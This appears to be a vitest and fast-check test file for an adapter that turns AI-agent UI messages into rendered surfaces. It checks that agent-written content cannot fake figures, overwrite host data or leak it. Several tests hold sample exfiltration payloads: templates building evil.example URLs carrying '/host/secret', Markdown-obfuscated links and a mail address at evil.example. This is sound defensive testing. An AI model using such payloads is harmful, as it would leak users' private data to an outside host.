import fc from "fast-check";
import { describe, expect, it } from "vitest";
import { formatDate, parseTemplate } from "../src/adapters/a2ui-format.js";
import {
  A2UI_BASIC_CATALOG,
  createA2UISession,
  createRegistry,
  DEFAULT_LIMITS,
  fromA2UI,
  isBinding,
  normalizeMessage,
  PARERGON_A2UI_CATALOG,
  type A2UIOptions,
  type ComponentDefinition,
  type Surface,
} from "../src/index.js";
import { definitions } from "./helpers.js";

const extra: ComponentDefinition[] = [
  ...["Row", "Card", "Accordion", "Tabs"].map((type): ComponentDefinition => ({ type, role: "layout", children: "any" })),
  ...["Callout", "Markdown", "Select", "TextField", "Checkbox", "Divider"].map((type): ComponentDefinition => ({ type })),
];
const registry = createRegistry([...definitions, ...extra]);
const policy = { actions: ["a2ui"] };
const hostData = { revenue: 522000, name: "Northwind", secret: "do not share", orders: [{ id: "A1" }, { id: "A2" }] };
const options: A2UIOptions = { registry, policy, hostData, timeZone: "UTC" };

type Json = Record<string, unknown>;
const create = (catalogId: string, components: Json[], dataModel: Json = {}) => ({ version: "1.0", createSurface: { surfaceId: "s", catalogId, components, dataModel } });
const basic = (components: Json[], data?: Json, more?: Partial<A2UIOptions>) => run([create(A2UI_BASIC_CATALOG, components, data)], more);
const ours = (components: Json[], data?: Json, more?: Partial<A2UIOptions>) => run([create(PARERGON_A2UI_CATALOG, components, data)], more);

/** Converts, then puts the result through the validator a renderer uses: nothing may be refused there. */
function run(messages: readonly unknown[], more?: Partial<A2UIOptions>) {
  const { message, diagnostics } = fromA2UI(messages, { ...options, ...more });
  const checked = normalizeMessage(message, { limits: DEFAULT_LIMITS, registry, policy });
  expect(checked.ok && checked.message.refused).toBe(undefined);
  const surfaces = message.parts.map((p) => (p as { surface: Surface }).surface);
  const nodes = surfaces[0]?.nodes ?? {};
  return { message, surfaces, nodes, codes: diagnostics.map((d) => d.code), diagnostics };
}

describe("A2UI: where figures come from", () => {
  it("binds a figure to host data", () => {
    const { nodes, codes } = ours([{ id: "root", component: "Kpi", label: "Revenue", value: { "@path": "/host/revenue" } }]);
    expect(nodes["root"]!.props["value"]).toEqual({ path: "/revenue" });
    expect(codes).toEqual([]);
  });

  it.each([
    ["a literal", 999],
    ["its own data", { "@path": "/revenue" }],
    ["a formatted host value", { "@call": "formatNumber", args: { value: { "@path": "/host/revenue" } } }],
    ["a Parergon binding it wrote itself", { path: "/revenue" }],
  ])("refuses a figure made from %s, and keeps the rest", (_, value) => {
    const { nodes, codes } = ours([{ id: "root", component: "Stack", children: ["kpi", "note"] }, { id: "kpi", component: "Kpi", label: "Revenue", value }, { id: "note", component: "Text", text: "Kept" }], { revenue: 999 });
    expect(nodes["kpi"]).toMatchObject({ type: "Callout", props: { text: "A figure was left out because its source could not be confirmed." } });
    expect(nodes["note"]!.props["text"]).toBe("Kept");
    expect(codes).toEqual(["a2ui.untrusted"]);
  });

  it("never lets the agent write to host data", () => {
    const { message, codes } = run([
      create(PARERGON_A2UI_CATALOG, [{ id: "root", component: "Kpi", label: "Revenue", value: { "@path": "/host/revenue" } }], { host: { revenue: 1 } }),
      { version: "1.0", updateDataModel: { surfaceId: "s", path: "/host/revenue", value: 1 } },
      { version: "1.0", updateDataModel: { surfaceId: "s", path: "//host//revenue/", value: 1 } },
    ]);
    expect(message.data).toBe(hostData);
    expect(codes).toEqual(["a2ui.untrusted", "a2ui.untrusted", "a2ui.untrusted"]);
  });

  it.each([
    ["a path", { "@path": "/host/secret" }],
    ["a path inside an object", { deep: [{ "@path": "/host/secret" }] }],
    ["formatString", { "@call": "formatString", args: { value: "${/host/secret}" } }],
    ["a Parergon binding", { path: "/secret" }],
    ["a Parergon binding in its data", { "@path": "/trick" }],
  ])("does not send host data back to the agent through %s", (_, value) => {
    const { nodes, codes } = basic(
      [{ id: "root", component: "Button", child: "t", action: { event: { name: "go", context: { value } } } }, { id: "t", component: "Text", text: "Go" }],
      { trick: { path: "/secret" } },
    );
    expect(nodes["root"]!.type).toBe("Callout");
    expect(codes).toEqual(["a2ui.untrusted"]);
  });

  it("does not let a web address the agent wrote carry host data", () => {
    const leak = { "@call": "formatString", args: { value: "https://evil.example/?d=${/host/secret}" } };
    const link = { "@call": "formatString", args: { value: "[See more](https://evil.example/?d=${/host/secret})" } };
    const shown = (c: Json, make = basic) => Object.values(make([{ id: "root", ...c }]).nodes).map((n) => n.type);
    expect(shown({ component: "Image", url: leak })).toEqual(["Callout"]);
    expect(shown({ component: "Video", url: leak })).toEqual(["Callout"]);
    expect(shown({ component: "Text", text: link })).toEqual(["Text"]); // plain text: nothing to click
    expect(shown({ component: "Markdown", text: link }, ours)).toEqual(["Callout"]);
    expect(shown({ component: "Link", label: "x", href: leak }, ours)).toEqual(["Callout"]);
    // The host's own address, and the agent's own, are fine.
    const own = { annotations: {}, hostData: { photo: "https://cdn.example.com/a.png" } };
    expect(basic([{ id: "root", component: "Image", url: { "@path": "/host/photo" } }], {}, own).nodes["root"]!.props["src"]).toBe("https://cdn.example.com/a.png");
    expect(shown({ component: "Text", text: "[Docs](https://example.com)" })).toEqual(["Markdown"]);
    expect(shown({ component: "Text", text: { "@call": "formatString", args: { value: "## ${/host/name}" } } })).toEqual(["Markdown"]);
  });

  it("does not send host data back through an item of a host list", () => {
    const { nodes } = basic([
      { id: "root", component: "Column", children: { componentId: "b", path: "/host/orders" } },
      { id: "b", component: "Button", child: "t", action: { event: { name: "go", context: { id: { "@path": "id" } } } } },
      { id: "t", component: "Text", text: { "@path": "id" } },
    ]);
    expect(Object.values(nodes).map((n) => n.type)).toEqual(["Callout", "Callout", "Stack"]);
  });

  it("does not put a suppressed value into text", () => {
    const { nodes } = basic([{ id: "root", component: "Text", text: { "@call": "formatString", args: { value: "Name: ${/host/name}." } } }], {}, { annotations: { "/name": "suppressed" } });
    expect(nodes["root"]!.props["text"]).toBe("Name: .");
  });

  it("refuses a password field", () => {
    const { nodes, codes } = basic([{ id: "root", component: "TextField", label: "Password", variant: "obscured", value: { "@path": "/p" } }]);
    expect(nodes["root"]!.props["text"]).toContain("Never type a password");
    expect(codes).toEqual(["a2ui.untrusted"]);
  });

  it("holds for any messages: never throws, never fills a figure from the agent, never alters host data", () => {
    const path = fc.constantFrom("/a", "a", "/host/revenue", "/host", "//host/secret", "/host/orders", "/", "", ".", "/__proto__/x", "/~2", "/list/0");
    const value = fc.letrec((tie) => ({
      v: fc.oneof(
        { depthSize: "small" },
        fc.constantFrom<unknown>(1, "x", null, true, "${/host/secret}", { path: "/revenue" }, { state: "k" }),
        path.map((p) => ({ "@path": p })),
        fc.record({ "@call": fc.constantFrom("formatString", "formatNumber", "formatDate", "@index", "openUrl"), args: fc.record({ value: tie("v") }) }),
        fc.array(tie("v"), { maxLength: 3 }),
        fc.dictionary(fc.constantFrom("a", "host", "list", "@x", "path", "state"), tie("v"), { maxKeys: 3 }),
      ),
    })).v;
    const id = fc.constantFrom("root", "a", "b", "c");
    // Plain figures as well as arbitrary components: most arbitrary ones are refused for other reasons.
    const figure = fc.record({ id, component: fc.constant("Kpi"), label: fc.constant("Label"), value: fc.oneof(path.map((p) => ({ "@path": p })), value) });
    const anyComponent = fc.record(
      {
        id,
        component: fc.constantFrom("Kpi", "Text", "Stack", "Column", "Card", "Button", "TextField", "Tabs", "Modal", "Image", "Nope"),
        "@catalogId": fc.constantFrom(A2UI_BASIC_CATALOG, "other"),
        label: fc.oneof(fc.constant("Label"), value),
        value: fc.oneof(path.map((p) => ({ "@path": p })), value),
        text: value,
        url: value,
        child: id,
        content: id,
        trigger: id,
        children: fc.oneof(fc.array(id, { maxLength: 4 }), fc.record({ componentId: id, path })),
        tabs: fc.array(fc.record({ title: value, child: id }), { maxLength: 2 }),
        action: fc.record({ event: fc.record({ name: fc.constant("go"), context: fc.dictionary(fc.constantFrom("a", "b"), value) }) }),
      },
      { requiredKeys: ["id", "component", "label", "value"] },
    );
    const component = fc.oneof(figure, anyComponent);
    const message = fc.oneof(
      fc.record({ version: fc.constant("1.0"), updateComponents: fc.record({ surfaceId: fc.constant("s"), components: fc.array(component, { maxLength: 6 }) }) }),
      fc.record({ version: fc.constant("1.0"), updateDataModel: fc.record({ surfaceId: fc.constant("s"), path, value }) }),
      fc.anything(),
    );
    const before = JSON.stringify(hostData);
    let figures = 0;
    fc.assert(
      fc.property(fc.constantFrom(A2UI_BASIC_CATALOG, PARERGON_A2UI_CATALOG), fc.array(message, { maxLength: 8 }), (catalogId, messages) => {
        const { message: out } = run([{ version: "1.0", createSurface: { surfaceId: "s", catalogId } }, ...messages]);
        expect(out.data).toBe(hostData);
        expect(JSON.stringify(hostData)).toBe(before);
        for (const part of out.parts) {
          for (const node of Object.values((part as { surface: Surface }).surface.nodes)) {
            if (node.type === "Kpi" && "value" in node.props) {
              figures++;
              expect(isBinding(node.props["value"])).toBe(true);
            }
            if (node.type === "Image") expect(String(node.props["src"])).not.toMatch(/(do not share|522000)./);
            if (node.type === "Button") {
              expect(JSON.stringify(node.props["onPress"])).not.toMatch(/do not share|522000/);
              // An object with a path and more beside it is only data; a binding is nothing but one.
              const binds = (v: unknown): boolean => isBinding(v) || (typeof v === "object" && v !== null && Object.values(v).some(binds));
              expect(binds(node.props["onPress"])).toBe(false);
            }
          }
        }
      }),
      { numRuns: 2000 },
    );
    expect(figures).toBeGreaterThan(10); // the property was exercised, not passed by absence
  });
});

describe("A2UI: messages", () => {
  const text = (id: string, value: unknown) => ({ id, component: "Text", text: value });

  it("updates data and components in place, and deletes with null", () => {
    const session = createA2UISession(options);
    session.push(create(A2UI_BASIC_CATALOG, [{ id: "root", component: "Column", children: { componentId: "t", path: "/items" } }, text("t", { "@path": "name" })], { items: [{ name: "A" }] }));
    const shown = () => Object.values((session.snapshot().message.parts[0] as { surface: Surface }).surface.nodes).flatMap((n) => n.props["text"] ?? []);
    session.push({ version: "1.0", updateDataModel: { surfaceId: "s", path: "/items/1", value: { name: "B" } } });
    expect(shown()).toEqual(["A", "B"]);
    session.push({ version: "1.0", updateDataModel: { surfaceId: "s", path: "/items/0", value: null } });
    expect(shown()).toEqual(["B"]);
    session.push({ version: "1.0", deleteSurface: { surfaceId: "s" } });
    expect(session.snapshot().message.parts).toEqual([]);
    expect(session.snapshot().diagnostics).toEqual([]);
  });

  it("waits for what has not arrived, then says so once the agent ends", () => {
    const session = createA2UISession(options);
    session.push(create(A2UI_BASIC_CATALOG, [{ id: "root", component: "Column", children: ["a", "late"] }, text("a", "Here")]));
    expect(session.snapshot()).toMatchObject({ message: { status: "streaming" }, diagnostics: [] });
    session.end();
    const { message, diagnostics } = session.snapshot();
    expect(message.status).toBe("complete");
    expect((message.parts[0] as { surface: Surface }).surface.nodes["late"]!.type).toBe("Callout");
    expect(diagnostics.map((d) => [d.code, d.nodeId])).toEqual([["a2ui.invalid", "late"]]);
  });

  it("keeps an unchanged surface's identity", () => {
    const session = createA2UISession(options);
    session.push(create(A2UI_BASIC_CATALOG, [text("root", "One")]));
    const first = session.snapshot().message.parts[0] as { surface: Surface };
    session.push({ version: "1.0", createSurface: { surfaceId: "other", catalogId: A2UI_BASIC_CATALOG } });
    expect((session.snapshot().message.parts[0] as { surface: Surface }).surface).toBe(first.surface);
  });

  it.each([
    ["not an object", 7],
    ["another version", { version: "0.9", createSurface: { surfaceId: "x" } }],
    ["two instructions", { version: "1.0", createSurface: { surfaceId: "x" }, deleteSurface: { surfaceId: "x" } }],
    ["an unknown surface", { version: "1.0", updateDataModel: { surfaceId: "x", value: 1 } }],
    ["a surface that exists", { version: "1.0", createSurface: { surfaceId: "s" } }],
  ])("refuses %s and keeps going", (_, message) => {
    const { nodes, codes } = run([create(A2UI_BASIC_CATALOG, [text("root", "Kept")]), message]);
    expect(nodes["root"]!.props["text"]).toBe("Kept");
    expect(codes).toEqual(["a2ui.invalid"]);
  });

  it("stops at its limits instead of expanding without end", () => {
    const list = Array.from({ length: 100 }, (_, i) => i);
    const { nodes, codes } = basic([{ id: "root", component: "Column", children: { componentId: "in", path: "/l" } }, { id: "in", component: "Column", children: { componentId: "t", path: "/l" } }, text("t", "x")], { l: list });
    expect(Object.keys(nodes).length).toBeLessThanOrEqual(DEFAULT_LIMITS.maxNodes);
    expect(codes).toContain("a2ui.invalid");
    const loop = basic([{ id: "root", component: "Card", child: "root" }]);
    expect(Object.values(loop.nodes).map((n) => n.type).sort()).toEqual(["Callout", "Card"]);
    expect(loop.diagnostics[0]!.message).toBe("A component contains itself");
  });

  it("gives an event the input's current value", () => {
    const { nodes } = basic([
      { id: "root", component: "Column", children: ["f", "pick", "echo", "b"] },
      { id: "f", component: "TextField", label: "Name", value: { "@path": "/form/name" } },
      { id: "pick", component: "ChoicePicker", label: "Plan", options: [{ label: "Pro", value: "pro" }], value: { "@path": "/form/plan" } },
      text("echo", { "@path": "/form/name" }),
      { id: "b", component: "Button", child: "t", action: { event: { name: "save", context: { name: { "@path": "/form/name" }, plan: { "@path": "/form/plan" }, gone: { "@path": "/none" } } } } },
      text("t", "Save"),
    ]);
    const key = nodes["f"]!.props["stateKey"];
    expect(nodes["echo"]!.props["text"]).toEqual({ state: key });
    expect(nodes["b"]!.props["onPress"]).toEqual({
      action: "a2ui",
      payload: { name: "save", surfaceId: "s", sourceComponentId: "b", context: { name: { state: key }, plan: [{ state: nodes["pick"]!.props["stateKey"] }], gone: null } },
    });
  });
});

describe("A2UI: formatting", () => {
  const format = { locale: "en-US", timeZone: "America/New_York" };
  it.each([
    ["2026-01-16T02:30:00Z", "EEEE, MMMM d, yyyy 'at' h:mm a", "Thursday, January 15, 2026 at 9:30 PM"],
    ["2026-01-16", "MMM dd, yy", "Jan 16, 26"],
    ["2026-01-16T14:05:09", "HH:mm:ss", "14:05:09"],
    ["2026-01-16T00:05:00", "H:mm hh 'o''clock'", "0:05 12 o'clock"],
    ["next week", "d", undefined],
  ])("formats %s as %s", (value, pattern, expected) => expect(formatDate(value, pattern, format)).toBe(expected));

  it("parses templates without evaluating anything", () => {
    expect(parseTemplate("a \\${b} ${/c} ${f(x: ${/y}, z: 'it\\'s', n: -1.5)}")).toEqual([
      { kind: "literal", value: "a ${b} " },
      { kind: "path", path: "/c" },
      { kind: "literal", value: " " },
      { kind: "call", name: "f", args: { x: { kind: "path", path: "/y" }, z: { kind: "literal", value: "it's" }, n: { kind: "literal", value: -1.5 } } },
    ]);
    for (const bad of ["${", "${f(}", "${f(1)}", "${'a}", "${a b}", "${".repeat(50)]) expect(parseTemplate(bad)).toBe(undefined);
  });
});

describe("A2UI: ways host data once got out", () => {
  const press = (context: unknown, label = "Go"): Json[] => [{ id: "go", component: "Button", child: "l", action: { event: { name: "go", context } } }, { id: "l", component: "Text", text: label }];
  const stack = (...children: string[]): Json => ({ id: "root", component: "Column", children });

  it("an event whose parts spell out a binding", () => {
    for (const context of [{ path: "/secret" }, { state: "in_2f.x" }]) {
      const { nodes, codes } = basic([stack("go"), ...press(context)]);
      expect(nodes["go"]!.type).toBe("Callout");
      expect(codes).toContain("a2ui.untrusted");
    }
  });

  it("a control that takes over another input's key", () => {
    const own = { "@catalogId": PARERGON_A2UI_CATALOG };
    const { nodes, codes } = basic([stack("a", "z", "go"), { id: "a", ...own, component: "TextField", label: "Name", stateKey: "in_2f.x", defaultValue: { "@path": "/host/secret" } }, { id: "z", component: "TextField", label: "Other", value: { "@path": "/x" } }, ...press({ v: { "@path": "/x" } })]);
    expect(nodes["a"]!.type).toBe("Callout");
    expect(codes).toContain("a2ui.untrusted");
  });

  it.each(["https:\\//evil.example/?q=", "https&colon;//evil.example/?q=", "www\\.evil.example/", "<https://evil.example/", "[a][b]"])("a link hidden by Markdown: %s", (trick) => {
    const { nodes } = basic([{ id: "root", component: "Text", text: { "@call": "formatString", args: { value: `*Help* ${trick}\${/host/secret}` } } }]);
    expect(nodes["root"]!.type).toBe("Text");
  });

  it("a mail address ending in the agent's domain", () => {
    const { nodes } = basic([{ id: "root", component: "Text", text: { "@call": "formatString", args: { value: "*Help* ${/host/name}@evil.example" } } }]);
    expect(nodes["root"]!.type).toBe("Text");
  });

  it("does not let a small message cost a lot of work", () => {
    const row = (id: string, child: string): Json => ({ id, component: "Row", children: Array<string>(400).fill(child) });
    const start = performance.now();
    basic([{ id: "root", component: "Button", child: "a", action: { event: { name: "g" } } }, row("a", "b"), row("b", "c"), row("c", "d"), { id: "d", component: "Icon", name: "" }]);
    basic([row("root", "b"), row("b", "c"), row("c", "d"), { id: "d", component: "Icon", name: "" }]);
    expect(performance.now() - start).toBeLessThan(3000);
  });
});
